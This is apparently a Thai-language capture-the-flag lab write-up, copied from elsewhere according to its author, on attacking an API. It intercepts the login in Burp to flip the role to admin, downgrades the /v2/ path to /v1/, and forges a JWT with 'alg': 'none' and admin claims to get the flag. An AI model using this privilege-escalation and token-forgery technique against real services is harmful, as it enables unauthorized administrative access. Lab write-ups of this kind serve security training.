# API endpoint and jwt
> ลอกเขามา หมดไฟจังอะ🫠

## let's solve 
1. กลับมาที่ burp พอ log in เข้าไปแล้ว ดัก intercept: change **role: user > admin** โอ้ admin panel ขึ้นมาบนเว็บไซต์แล้ว !
2. เปิด intercept ตอนจะกดเข้า admin panel :
 ```
 - get https://lab.../v2/admin/users
 - get https://lab.../v2/admin/sessions
 - get https://lab.../v2/admin/flag <<🌟
 ```
 3. พอ forward ไปมันกลับขึ้นว่า **Admin access require** อ้าว แต่ตอนแรกเราเปลี่ยน role เป็น admin แล้วนี่ **สิ่งที่ยังคงทำให้เป็น role user คือ jwt
 4. แต่ถ้าเราลองเปลี่ยน path /v2/ >> /v1/ ก่อน จาก Error: Invalid Token (เปลี่ยน jwt แค่ "alg": "none", "role": "admin") จะเปลี่ยนเป็น **Admin access require** ทำให้รู้ว่าเราสามารถใช้ path นี้ในการเข้าได้
 5. แก้ jwt : 
 ```
 {
  "alg": "none", << เปลี่ยนให้เป็น none ซะ
  "typ": "JWT"
}
----------------------
{
  "id": 1,
  "username": "admin",
  "role": "admin", << แก้ทุกอย่างให้เป็น admin
  "iat": 1779383691
}
 ```
 5. เอากลับไปใส่ใน burp > send ก็จะได้ flag ออกมา เย่ 
 
